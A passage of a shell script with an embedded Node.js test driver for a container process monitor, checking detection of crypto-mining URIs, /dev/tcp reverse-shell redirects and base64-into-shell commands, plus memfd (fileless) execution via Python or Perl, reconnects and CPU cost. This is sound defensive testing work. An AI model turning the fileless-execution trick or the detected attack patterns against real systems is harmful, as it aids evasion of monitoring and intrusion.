        for (const token of ['40001', '40002', '40003']) {
            const child = await started(s1.records, AGENT[A], says(`sleep ${token}`));
            found.push(await until('the shell', () => lastProgram(s1.records, AGENT[A], (p) => p.pid === child.ppid), 8000));
        }
        const [mining, reverse, encoded] = found;
        info(`A33 signals: ${JSON.stringify(found.map((program) => program.signals))}; long command: args ${encoded.cmd.args}, rawLength ${encoded.cmd.rawLength}, text ${encoded.cmd.text.length} chars, truncated ${encoded.cmd.truncated}`);
        return first(
            !mining.signals.uriSchemes.includes('stratum+tcp') && `schemes ${mining.signals.uriSchemes}`,
            reverse.signals.devTcpRedirect !== true && 'no /dev/tcp signal',
            (encoded.signals.base64Decode !== true || encoded.signals.pipeToShell !== true) && 'no base64-into-shell signal past the cut',
            !/<argument length=\d+>/.test(encoded.cmd.text) && `the long word is not published as its length: ${encoded.cmd.text.slice(-120)}`,
            /[0-9a-f]{40,}/.test(found.map((program) => program.cmd.text.replace(/keyed=[0-9a-f]+/g, '')).join(' ')) && 'a plain digest of withheld text is published',
            encoded.cmd.text.includes('xxxxxxxx') && 'the long word itself is in the text',
            !(encoded.cmd.args >= 70) && `argument count ${encoded.cmd.args}`,
            Buffer.byteLength(encoded.cmd.text) > 4096 && `command text of ${Buffer.byteLength(encoded.cmd.text)} bytes`,
        );
    });

    await check('a burst of nine programs whose scripts are refused does not disturb the one-second rhythm', async () => {
        const mark = s1.records.length;
        const polls = inventory.status().completedPolls;
        const began = Date.now();
        for (let at = 1; at <= 9; at += 1) await plant(A, ['node', '-r', '/tmp/keep.js', `/tmp/burst${at}.js`, `46${String(at).padStart(3, '0')}`]);
        await sleep(Math.max(0, 12_000 - (Date.now() - began)));
        const rate = (inventory.status().completedPolls - polls) / ((Date.now() - began) / 1000);
        const seen = new Set(programsIn(s1.records, mark).filter((program) => /(?:^| )4600[1-9](?: |$)/.test(String(program.cmd?.text))).map((program) => program.cmd.text.match(/(?:^| )(4600[1-9])(?: |$)/)[1])).size;
        const overruns = gaps(s1.records.slice(mark), 'overrun');
        info(`burst: ${seen} of 9 programs reported, ${rate.toFixed(2)} polls per second, overrun gaps ${overruns.length}`);
        return first(seen !== 9 && `${seen} of the 9 programs were reported`, rate < 0.85 && `${rate.toFixed(2)} polls per second`, overruns.length && `overrun gaps: ${JSON.stringify(overruns.map((gap) => gap.to - gap.from))}`);
    });

    await check('sixty programs with a 120 KiB argument each: all reported, rhythm kept, nobody blamed', async () => {
        const mark = s1.records.length;
        const polls = inventory.status().completedPolls;
        const began = Date.now();
        await plant(A, ['sh', '-c', 'big=$(head -c 120000 /dev/zero | tr "\\000" x); i=0; while [ $i -lt 60 ]; do sh -c "sleep 4700$i; true" sh "$big" & i=$((i + 1)); done; wait']);
        const large = () => new Set(programsIn(s1.records, mark).filter((program) => program.owner?.agent === AGENT[A] && program.cmd?.rawLength >= 120_000).map((program) => program.pid));
        await until('the sixty programs', () => large().size >= 60, 40_000).catch(() => null);
        const took = Date.now() - began;
        await sleep(6000);
        const rate = (inventory.status().completedPolls - polls) / ((Date.now() - began) / 1000);
        const sample = programsIn(s1.records, mark).find((program) => program.cmd?.rawLength >= 120_000);
        const later = s1.records.slice(mark);
        const trouble = later.filter((record) => record.t === 'gap' && (record.reason === 'overrun' || (record.reason === 'degraded' && record.scope !== AGENT[A])));
        const own = later.filter((record) => record.t === 'gap' && record.reason === 'degraded' && record.scope === AGENT[A]).length;
        const unreadable = programsIn(s1.records, mark).filter((program) => program.cmd?.rawLength >= 120_000 && program.cmd?.unreadable).length;
        info(`large command lines: ${large().size} of 60 reported after ${took} ms; ${rate.toFixed(2)} polls per second; degraded gaps for the agent itself ${own}; other gaps ${JSON.stringify(trouble.map((gap) => `${gap.reason}/${gap.scope}/${gap.detail || ''}`))}; a text as published: ${JSON.stringify(String(sample?.cmd?.text).slice(0, 110))}; resident ${Math.round(process.memoryUsage().rss / MIB)} MiB`);
        return first(
            large().size < 60 && `only ${large().size} of 60 were reported`,
            rate < 0.85 && `${rate.toFixed(2)} polls per second`,
            trouble.length && `gaps: ${JSON.stringify(trouble.map((gap) => `${gap.reason}/${gap.scope}/${gap.detail || ''}`))}`,
            unreadable && `${unreadable} of them were published as unreadable`,
            sample && Buffer.byteLength(sample.cmd.text) > 4096 && 'a command text over 4 KiB',
            sample && sample.cmd.text.includes('xxxxxxxxxxxxxxxx') && 'the long argument is published',
        );
    });

    await check('A38 a 200 MiB program is fingerprinted and handed over without holding it in memory', async () => {
        await plant(A, ['/tmp/prog-big', '44001']);
        const program = await started(s1.records, AGENT[A], says('44001'));
        const began = Date.now();
        const print = await until('its fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 120_000);
        if (!print.sha256) return `not fingerprinted: ${JSON.stringify(print)}`;
        const hashed = Date.now() - began;
        const before = process.memoryUsage().rss;
        const got = await inventory.resolveFile({ id: idOf(program), which: 'exe', sha256: print.sha256 });
        if (!got.ok) return `refused: ${got.code}`;
        const body = await bodyOf(got.stream);
        const growth = (body.peak - before) / MIB;
        info(`A38 fingerprint after ${hashed} ms; hand-over of ${body.bytes} bytes grew this process by ${growth.toFixed(1)} MiB at most`);
        return first(print.bytes !== 200 * MIB && `bytes ${print.bytes}`, body.bytes !== 200 * MIB && `sent ${body.bytes}`, body.sha256 !== print.sha256 && 'digest differs', growth >= 64 && `memory grew by ${growth.toFixed(1)} MiB`);
    });

    await check('a program run from memory (memfd) is still reported, with the fact that it has no file', async () => {
        const tools = (await inside(A, ['sh', '-c', 'command -v perl; command -v python3; uname -m; true'])).trim().split('\n');
        const number = tools.at(-1) === 'x86_64' ? 319 : 279;
        if (tools.some((tool) => tool.endsWith('/python3'))) {
            await plant(A, ['python3', '-c', 'import os\nfd = os.memfd_create("memname7711q", 0)\nos.set_inheritable(fd, True)\nos.write(fd, open("/bin/sleep", "rb").read())\nos.execv("/proc/self/fd/%d" % fd, ["memfd-sleep", "43001"])']);
        } else if (tools.some((tool) => tool.endsWith('/perl'))) {
            await plant(A, ['perl', '-e', 'my $n = "memname7711q"; my $fd = syscall($ARGV[0], $n, 0); die "memfd" if $fd < 0; open(my $in, "<", "/bin/sleep") or die; binmode $in; open(my $out, ">&=", $fd) or die; binmode $out; { local $/; my $data = <$in>; print {$out} $data; } select((select($out), $| = 1)[0]); exec {"/proc/self/fd/$fd"} "memfd-sleep", "43001"; die "exec $!";', String(number)]);
        } else {
            return { skip: 'neither perl nor python3 in the image to create a memory file' };
        }
        await sleep(1500);
        const memoryPids = fs.readdirSync('/proc').filter((name) => /^\d+$/.test(name)).filter((name) => {
            try { return fs.readlinkSync(`/proc/${name}/exe`).startsWith('/memfd:memname7711q'); } catch { return false; }
        }).map(Number);
        if (!memoryPids.length) return { skip: 'the test could not start a program from a memory file in this image' };
        const program = await until('the program in the stream', () => programsIn(s1.records).filter((candidate) => memoryPids.includes(candidate.pid) && candidate.owner?.agent === AGENT[A]).at(-1), 12_000).catch(() => null);
        if (!program) return 'a program that runs from memory is running but never appeared in the stream';
        info(`memfd program as first reported: cmd ${JSON.stringify(program.cmd)}`);
        await sleep(7000);
        const latest = lastProgram(s1.records, AGENT[A], (p) => p.pid === program.pid) || program;
        const print = fingerprintOf(s1.records, idOf(latest), 'exe');
        info(`memfd program: exe ${JSON.stringify(latest.exe)}; fingerprint ${JSON.stringify(print && { sha256: print.sha256, unavailable: print.unavailable, reason: print.reason })}`);
        return first(latest.exe.memory !== true && `nothing in the record says that the program runs from a memory file: ${JSON.stringify(latest.exe)}`,
            JSON.stringify(s1.records).includes('memname7711q') && 'the name the program chose for its memory file is published',
            !print && 'no fingerprint record, not even an unavailable one');
    });

    let cursorBeforeOff = null;
    await check('A4 a switched-off agent: gap, nothing collected, file request refused; switched on: closed gap and its programs again', async () => {
        const mainB = lastProgram(s1.records, AGENT[B], says('sleep 601'));
        if (!mainB) return 'the second test agent was never seen';
        const printB = await until('its fingerprint', () => fingerprintOf(s1.records, idOf(mainB), 'exe'), 20_000);
        cursorBeforeOff = cursorOf(s1.records);
        const mark = s1.records.length;
        const off = setPolicy([...realAgents, AGENT[B]], [AGENT[A]]);
        if (!off.ok) return `the policy was refused: ${off.code}`;
        await until('the gap for the agent', () => s1.records.slice(mark).find((record) => record.t === 'gap' && record.reason === 'monitoring-off' && record.scope === AGENT[B]), 8000);
        const offAt = s1.records.length;
        await plant(B, ['/tmp/prog-b4', '45001']);
        // Ploinky's own engine client, as its exec feature calls it: the container addressed by id, then by name.
        const idOfB = String(JSON.parse(await podman(['container', 'inspect', mine(B)]))[0].Id);
        const idOfA = String(JSON.parse(await podman(['container', 'inspect', mine(A)]))[0].Id);
        await podman(['container', 'exec', '--interactive', idOfB, '/usr/bin/env', '-i', 'PATH=/usr/local/bin:/usr/bin:/bin', 'sh', '-c', 'sleep 3; true', 'sh', 'offcanaryid8841x']);
        await podman(['exec', mine(B), 'sh', '-c', 'sleep 3; true', 'sh', 'offcanaryname8842x']);
        await podman(['container', 'exec', '--interactive', idOfA, '/usr/bin/env', '-i', 'PATH=/usr/local/bin:/usr/bin:/bin', 'sh', '-c', 'sleep 3; true', 'sh', 'oncanaryid8843x']);
        await sleep(6000);
        const during = s1.records.slice(offAt);
        const engineClients = programsIn(during).filter((program) => program.owner?.kind === 'ploinky' && program.name === 'podman');
        const withheld = engineClients.filter((program) => /^\S+ <withheld words=\d+>$/.test(String(program.cmd?.text))).length;
        const ploinkyOwned = JSON.stringify(programsIn(s1.records).filter((program) => program.owner?.kind === 'ploinky'));
        const engineLeak = ['offcanaryid8841x', 'offcanaryname8842x'].filter((canary) => JSON.stringify(s1.records).includes(canary))
            .concat(ploinkyOwned.includes('oncanaryid8843x') ? ['oncanaryid8843x (in a record of Ploinky\'s own programs)'] : []);
        info(`A4 Ploinky's own podman clients seen while the agent was off: ${engineClients.length}, published as the program word and a count: ${withheld}; for example ${JSON.stringify(engineClients[0]?.cmd?.text)}`);
        if (engineLeak.length) return `a word of a command run through Ploinky's own engine client is in the stream: ${engineLeak.join(', ')}`;
        if (engineClients.length !== withheld) return `${engineClients.length - withheld} engine client records carry more than the program word`;
        const leaked = programsIn(during).filter((program) => program.owner?.agent === AGENT[B]).length
            + during.filter((record) => record.t === 'usage' && record.samples.some((sample) => sample[0] === mainB.pid)).length
            + during.filter((record) => (record.t === 'fingerprint' || record.t === 'exited') && record.id.pid === mainB.pid).length;
        const refused = await inventory.resolveFile({ id: idOf(mainB), which: 'exe', sha256: printB.sha256 });
        refused.stream?.destroy?.();
        const replay = follow(inventory, cursorBeforeOff);
        await sleep(500);
        const replayed = programsIn(replay.records).filter((program) => program.owner?.agent === AGENT[B]).length;
        replay.close();
        const onMark = s1.records.length;
        const on = setPolicy(realAgents, [AGENT[A]]);
        if (!on.ok) return `the policy was refused: ${on.code}`;
        const closed = await until('the closed gap', () => s1.records.slice(onMark).find((record) => record.t === 'gap' && record.reason === 'monitoring-off' && record.scope === AGENT[B] && record.to > record.from), 8000);
        const back = await until('the agent\'s programs again', () => lastProgram(s1.records, AGENT[B], says('45001'), onMark), 10_000);
        info(`A4 off interval reported as ${closed.to - closed.from} ms; refusal ${refused.code}; replay from before the switch carried ${replayed} programs of the agent`);
        return first(
            leaked && `${leaked} records about the agent while it was off`,
            (refused.ok !== false || refused.code !== 'monitoring_off') && `file request answered ${JSON.stringify({ ok: refused.ok, code: refused.code })}`,
            replayed && `${replayed} of its programs replayed to a reconnecting subscriber`,
            closed.to - closed.from < 5000 && `the gap covers only ${closed.to - closed.from} ms`,
            back.exe.path !== '/tmp/prog-b4' && `path ${back.exe.path}`,
        );
    });

    await check('A29 a subscriber that reconnects with its cursor gets every record once, in order', async () => {
        const cursor = cursorOf(s1.records);
        const lastSeen = Number(cursor.split('.')[1]);
        s1.close();
        await plant(A, ['/tmp/prog-a1', '41001']);
        await plant(A, ['/tmp/prog-a8', '2.6']);
        await sleep(6000);
        s1 = follow(inventory, cursor);
        await sleep(2500);
        const numbered = s1.records.slice(1).map((record) => record.s);
        const ordered = numbered.every((seq, at) => at === 0 || seq > numbered[at - 1]);
        const holes = numbered.length ? numbered.at(-1) - lastSeen - numbered.length : 0;
        info(`A29 replayed and live after the cursor: ${numbered.length} records, ${holes} sequence numbers missing`);
        return first(
            s1.records[0].t !== 'hello' && 'no hello first',
            s1.records[0].s !== lastSeen && `hello position ${s1.records[0].s}, cursor ${lastSeen}`,
            s1.records.some((record) => record.t === 'gap' && record.scope === 'all') && 'a gap although the cursor was usable',
            !ordered && 'records out of order or repeated',
            numbered[0] !== lastSeen + 1 && `first record ${numbered[0]} after cursor ${lastSeen}`,
            holes !== 0 && `${holes} records missing`,
            !programsIn(s1.records).some((program) => says('41001')(program)) && 'the program started meanwhile is missing',
            !s1.records.some((record) => record.t === 'exited') && 'the exit that happened meanwhile is missing',
        );
    });

    await check('A29 after every subscriber was away for longer than the grace time: a gap with the real interval, then a fresh snapshot', async () => {
        const cursor = cursorOf(s1.records);
        const epoch = cursor.split('.')[0];
        s1.close();
        const left = Date.now();
        await until('the sampler to stop', () => !inventory.status().running, 75_000);
        const stoppedAfter = Date.now() - left;
        await sleep(3000);
        s1 = follow(inventory, cursor);
        const gap = s1.records.find((record) => record.t === 'gap' && record.scope === 'all' && record.reason !== 'monitoring-off');
        const snapshot = await until('a fresh snapshot', () => s1.records.find((record) => record.t === 'snapshot'), 20_000);
        info(`A29 sampler stopped ${stoppedAfter} ms after the last subscriber left; gap ${JSON.stringify(gap)}`);
        return first(
            !gap && 'no gap for the lost interval',
            gap && gap.reason !== 'sampler-stopped' && `reason ${gap.reason}`,
            gap && !(gap.from >= left - 12_000 && gap.from <= left + stoppedAfter + 2000 && gap.to > left + stoppedAfter - 2000) && `interval ${gap.from}..${gap.to}, subscriber left at ${left}`,
            s1.records[0].e === epoch && 'the epoch did not change',
            !snapshot.programs.length && 'an empty snapshot',
            s1.records[0].policy?.revision !== revision - 1 && 'the switch list was lost',
        );
    });

    await check('A16 a container started while the stream is open is attributed from its first sample; a program on its own tmpfs is fingerprinted', async () => {
        const mark = s1.records.length;
        const began = Date.now();
        await startContainer(R, ['--cap-add', 'SYS_ADMIN', '--user', 'root', '-v', `${plan.scratch}/code:/code:ro`], plan.image, ['sleep', '602']);
        const main = await until('its own program', () => lastProgram(s1.records, AGENT[R], says('sleep 602'), mark), 15_000);
        info(`A16 new container attributed ${Date.now() - began} ms after the run call`);
        const mounted = await inside(R, ['sh', '-c', 'mkdir -p /mnt/t && mount -t tmpfs none /mnt/t && cp /bin/sleep /mnt/t/prog-t && echo ok']).catch((error) => String(error?.stderr || error));
        if (!mounted.includes('ok')) return first(main.owner.container !== R && `owner ${JSON.stringify(main.owner)}`) || { skip: `attributed correctly, but the tmpfs could not be mounted: ${mounted.trim().split('\n').at(-1)}` };
        await plant(R, ['/mnt/t/prog-t', '42001']);
        const program = await started(s1.records, AGENT[R], says('42001'));
        const print = await until('its fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 20_000);
        info(`program on the container's own tmpfs: exe ${JSON.stringify(program.exe)}`);
        return first(main.owner.container !== R && `owner ${JSON.stringify(main.owner)}`, main.uid !== 0 && `uid ${main.uid}`, print.sha256 !== sleepDigest && `fingerprint ${JSON.stringify(print)}`);
    });

    await sleep(1500);
    s1.close();
    inventory.close();
    await sleep(1500);

    await check('a container replaced under the same name between two polls is listed again and carries the new image at once', async () => {
        const slowReader = createReader();
        const slow = createProcessInventory({
            procRoot: '/proc', reader: slowReader, listContainers: makeListContainers(slowReader),
            containersStamp: inputs.createContainersStamp({ reader: slowReader }),
            locationRules: inputs.ROUTER_LOCATION_RULES, grantHolders: () => [], lastReinstall: inputs.createLastReinstallReader(),
            workspaceRoot: plan.liveWorkspace, supported: true, options: { intervalMs: 8000 },
        });
        try {
            slow.setPolicy({ revision: 1, off: realAgents }, { setBy: 'agent:secmonTest/driver' });
            const stream = follow(slow);
            const old = await until('the container before its replacement', () => lastProgram(stream.records, AGENT[B], says('sleep 601')), 30_000);
            await until('a quiet poll', () => slow.status().completedPolls >= 3, 40_000);
            const polls = slow.status().completedPolls;
            await until('the next poll', () => slow.status().completedPolls > polls, 12_000);
            const pollsBefore = slow.status().completedPolls;
            const mark = stream.records.length;
            await removeContainer(B);
            await startContainer(B, [...AS_USER, '-v', `${plan.scratch}/code:/code:ro`], plan.image2, ['sleep', '603']);
            const between = slow.status().completedPolls === pollsBefore;
            const fresh = await until('the replacement', () => lastProgram(stream.records, AGENT[B], says('sleep 603'), mark), 30_000);
            const identity = JSON.parse(await podman(['container', 'inspect', B]))[0];
            info(`replacement ${between ? 'fitted between two polls' : 'was seen half way by a poll'}; owner before ${JSON.stringify({ imageId: old.owner.imageId.slice(0, 12), instance: old.owner.instance })}, after ${JSON.stringify({ imageId: fresh.owner.imageId.slice(0, 12), instance: fresh.owner.instance })}`);
            stream.close();
            return first(
                fresh.owner.imageId !== identity.Image && `image id ${fresh.owner.imageId}, the engine says ${identity.Image}`,
                fresh.owner.instance !== String(identity.Id).slice(0, 12) && `instance ${fresh.owner.instance}`,
                fresh.owner.imageId === old.owner.imageId && 'the old image id',
                !between && { skip: 'a poll saw the container half way, so the same-name case was not exercised (the new identity was reported correctly)' },
            );
        } finally {
            slow.close();
        }
    });

    await check('the whole run: no program left unknown, short pending times, nothing collected about a real agent, no lost polls', async () => {
        const unknown = gaps(everything, 'monitoring-off', 'unknown');
        const pending = gaps(everything, 'monitoring-off', 'pending').filter((gap) => gap.to > gap.from).map((gap) => gap.to - gap.from);
        const real = new Set(realAgents);
        const aboutReal = programsIn(everything).filter((program) => real.has(program.owner?.agent)).length;
        const text = JSON.stringify(everything);
        const leaked = CANARIES.filter((canary) => text.includes(canary));
        const overruns = gaps(everything, 'overrun');
        const degraded = gaps(everything, 'degraded');
        const digests = programsIn(everything).filter((program) => /sha256=|[0-9a-f]{40,}/.test(String(program.cmd?.text).replace(/keyed=[0-9a-f]+/g, ''))).length;
        const keys = [...new Set(everything.filter((record) => record.t === 'hello').map((record) => record.inlineKey))];
        info(`inline digest key ids announced: ${JSON.stringify(keys)}; command texts that carry a plain digest: ${digests}`);
        info(`whole run: ${everything.length} records; pending intervals ${JSON.stringify(pending)} ms; degraded ${JSON.stringify(degraded.map((gap) => `${gap.scope} at record ${gap.s} of ${gap.e.slice(0, 6)}`))}; overruns ${overruns.length}; container list asked ${listCalls} times`);
        return first(
            unknown.length && `${unknown.length} gap records for programs of unknown owner`,
            pending.some((ms) => ms > 15_000) && `a namespace stayed pending for ${Math.max(...pending)} ms`,
            aboutReal && `${aboutReal} program records about real agents although all were switched off`,
            leaked.length && `visible in the stream: ${leaked.join(', ')}`,
            overruns.length && `${overruns.length} overrun gaps: ${JSON.stringify(overruns.slice(0, 3))}`,
            digests && `${digests} command texts carry a plain digest of withheld text`,
            keys.some((key) => !/^[0-9a-f]{8}$/.test(String(key))) && `hello records without a key id: ${JSON.stringify(keys)}`,
        );
    });
}

async function fleetPass() {
    await check('the real container list names every running agent container, with first process, image and mounts', readFleet);
    if (!realAgents.length) return;
    await startContainer(A, [...AS_USER, '-v', `${plan.scratch}/code:/code:ro`], plan.image, ['sleep', '600']);
    const { inventory } = inputs.createRouterInventory({ reader, listContainers });
    inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'agent:secmonTest/driver' });
    const stream = follow(inventory);
    try {
        await check('every agent monitored: each has programs in the stream, none is unknown, details arrive for all', async () => {
            if (stream.records[0].supported !== true) return `not supported: ${stream.records[0].reason}`;
            await until('a snapshot', () => stream.records.find((record) => record.t === 'snapshot'), 40_000);
            let quiet = 0;
            let seen = 0;
            for (let waited = 0; waited < 120 && quiet < 10; waited += 1) {
                await sleep(1000);
                const now = stream.records.filter((record) => record.t === 'fingerprint').length;
                quiet = now === seen ? quiet + 1 : 0;
                seen = now;
            }
            const programs = programsIn(stream.records);
            const byOwner = {};
            for (const program of programs) { const key = program.owner?.agent || program.owner?.kind; byOwner[key] = (byOwner[key] || new Set()).add(program.pid); }
            const counts = Object.fromEntries(Object.entries(byOwner).map(([key, pids]) => [key, pids.size]));
            const prints = stream.records.filter((record) => record.t === 'fingerprint');
            const reasons = {};
            for (const print of prints) { const key = print.sha256 ? 'sha256' : `${print.unavailable}/${print.reason}`; reasons[key] = (reasons[key] || 0) + 1; }
            const locations = {};
            for (const program of programs) { const key = `${program.exe.location}`; locations[key] = (locations[key] || 0) + 1; }
            info(`fleet: programs by owner ${JSON.stringify(counts)}`);
            info(`fleet: fingerprint records ${JSON.stringify(reasons)}; executable locations ${JSON.stringify(locations)}`);
            info(`fleet: degraded gaps ${JSON.stringify(gaps(stream.records, 'degraded').map((gap) => `${gap.scope} at record ${gap.s}`))}; pending intervals ${JSON.stringify(gaps(stream.records, 'monitoring-off', 'pending').filter((gap) => gap.to > gap.from).map((gap) => gap.to - gap.from))} ms; ${stream.records.length} records`);
            // What the monitor will have to work with: the last state of every program, and its final answers.
            const ownerOf = (program) => program.owner?.agent || program.owner?.kind;
            const latest = new Map();
            for (const program of programs) latest.set(`${program.pid}:${program.start}:${program.gen}`, program);
            const gone = new Set(stream.records.filter((record) => record.t === 'exited').map((record) => `${record.id.pid}:${record.id.start}`));
            const temporary = prints.filter((print) => /reader-unavailable|reader-restarted|timeout/.test(String(print.reason || '')));
            const unanswered = [];
            const refused = {};
            const elsewhere = {};
            const scripts = {};
            for (const program of latest.values()) {
                if (gone.has(`${program.pid}:${program.start}`)) continue;
                const print = fingerprintOf(stream.records, idOf(program), 'exe');
                if (!print) unanswered.push(`${ownerOf(program)} ${program.exe.path}`);
                else if (!print.sha256) { const key = `${ownerOf(program)} ${program.exe.path} -> ${print.unavailable}: ${String(print.reason).slice(0, 90)}`; refused[key] = (refused[key] || 0) + 1; }
                if (program.exe.location === 'other') { const key = `${ownerOf(program)} ${program.exe.path}`; elsewhere[key] = (elsewhere[key] || 0) + 1; }
                if (program.script.status === 'found') { const key = `${ownerOf(program)}: ${program.script.location}`; scripts[key] = (scripts[key] || 0) + 1; }
            }
            const top = (object, count) => Object.entries(object).sort((x, y) => y[1] - x[1]).slice(0, count).map(([key, times]) => `${times}x ${key}`).join(' | ');
            info(`fleet: live programs at the end ${[...latest.values()].filter((program) => !gone.has(`${program.pid}:${program.start}`)).length}; without any fingerprint answer ${unanswered.length}${unanswered.length ? `: ${[...new Set(unanswered)].slice(0, 6).join(' | ')}` : ''}`);
            info(`fleet: executables whose last answer is not a fingerprint: ${top(refused, 12) || 'none'}`);
            info(`fleet: executables with location other: ${top(elsewhere, 14) || 'none'}`);
            info(`fleet: scripts found, by agent and location: ${top(scripts, 30) || 'none'}`);
            const silent = realAgents.filter((agent) => !counts[agent]);
            return first(
                temporary.length && `${temporary.length} fingerprint records carry a temporary reader failure, for example ${JSON.stringify({ unavailable: temporary[0].unavailable, reason: temporary[0].reason })}`,
                gaps(stream.records, 'degraded').length && `${gaps(stream.records, 'degraded').length} degraded gaps on a clean start`,
                unanswered.length && `${unanswered.length} live programs have no fingerprint answer at all`,
                silent.length && `no program reported for ${silent.join(', ')}`,
                gaps(stream.records, 'monitoring-off', 'unknown').length && 'programs of unknown owner',
                gaps(stream.records, 'monitoring-off', 'pending').some((gap) => gap.to - gap.from > 15_000) && 'a namespace stayed pending for more than 15 s',
                programs.some((program) => !program.cmd || !program.exe || !program.signals) && 'a program without details',
            );
        });
        await check('A12 cost with the normal fleet: under 2% of one core, and the container list is not asked again', async () => {
            const { percent, listCalls: asked } = await measureCpu('normal fleet', 60);
            return first(percent >= 2 && `${percent.toFixed(2)}% of one core`, asked > 2 && `the container list was asked ${asked} times in a quiet minute`);
        });
        await check('A12 cost with about 1,000 more processes: under 2% of one core', async () => {
            await plant(A, ['sh', '-c', 'i=0; while [ $i -lt 900 ]; do sleep 900 & i=$((i + 1)); done; wait']);
            await until('the processes to be reported', () => new Set(programsIn(stream.records).filter((program) => program.owner?.agent === AGENT[A]).map((program) => program.pid)).size >= 900, 120_000);
            await sleep(15_000);
            info(`processes in the table now: ${fs.readdirSync('/proc').filter((name) => /^\d+$/.test(name)).length}`);
            const { percent } = await measureCpu('with 900 more processes', 45);
            return first(percent >= 2 && `${percent.toFixed(2)}% of one core`, gaps(stream.records, 'overrun').length && `${gaps(stream.records, 'overrun').length} overrun gaps`);
        });
    } finally {
        stream.close();
        inventory.close();
    }
}

try {
    await reader.start();
    if (plan.mode === 'fleet') await fleetPass(); else await scopedPass();
} catch (error) {
    report('FAIL', 'driver', `stopped: ${error?.stack || error}`);
}
await reader.stop().catch(() => {});
for (const name of OWN) await removeContainer(name).catch(() => {});
await sleep(1500);
const count = (kind) => results.filter((result) => result === kind).length;
console.log(`DRIVER-SUMMARY ${count('PASS')} passed, ${count('FAIL')} failed, ${count('SKIP')} skipped`);
process.exit(count('FAIL') ? 1 : 0);
JS

PLAN="$("$NODE" -e 'const [mode, worktree, liveWorkspace, scratch, image, image2, a, b, r] = process.argv.slice(1);
console.log(JSON.stringify({ mode, worktree, liveWorkspace, scratch, image, image2, names: { a, b, r } }));' \
    "$MODE" "$WORKTREE" "$LIVE_WORKSPACE" "$SCRATCH" "$IMAGE" "$IMAGE2" "$NAME_A" "$NAME_B" "$NAME_R" </dev/null)"

ATTEMPTED=1
set +e
(cd "$SCRATCH" && PLOINKY_WORKSPACE_ROOT="$LIVE_WORKSPACE" "$NODE" "$SCRATCH/driver.mjs" "$PLAN" </dev/null 2>&1)
DRIVER_STATUS=$?
set -e
[ "$DRIVER_STATUS" = 0 ] || FAILURES=$((FAILURES + 1))

for name in "$NAME_A" "$NAME_B" "$NAME_R"; do
    podman rm -f -t 2 "$name" >/dev/null 2>&1 </dev/null || true
done
sleep 1
if [ "$(helpers_running)" = 0 ]; then result PASS "no reader helper left running"; else result FAIL "no reader helper left running" "$(helpers_running) still there"; fi
podman ps -a --format '{{.Names}}' </dev/null | sort > "$SCRATCH/after.txt"
if cmp -s "$SCRATCH/before.txt" "$SCRATCH/after.txt"; then result PASS "container list identical to before"; else result FAIL "container list identical to before" "$(diff "$SCRATCH/before.txt" "$SCRATCH/after.txt" | tr '\n' ' ')"; fi
ls -A /dev/shm | sort > "$SCRATCH/shm-after.txt"
if cmp -s "$SCRATCH/shm-before.txt" "$SCRATCH/shm-after.txt"; then result PASS "the Box's /dev/shm is as before"; else result FAIL "the Box's /dev/shm is as before" "$(diff "$SCRATCH/shm-before.txt" "$SCRATCH/shm-after.txt" | tr '\n' ' ')"; fi
echo "SCRIPT-RESULT mode=$MODE driver-exit=$DRIVER_STATUS failures=$FAILURES"
[ "$FAILURES" = 0 ]
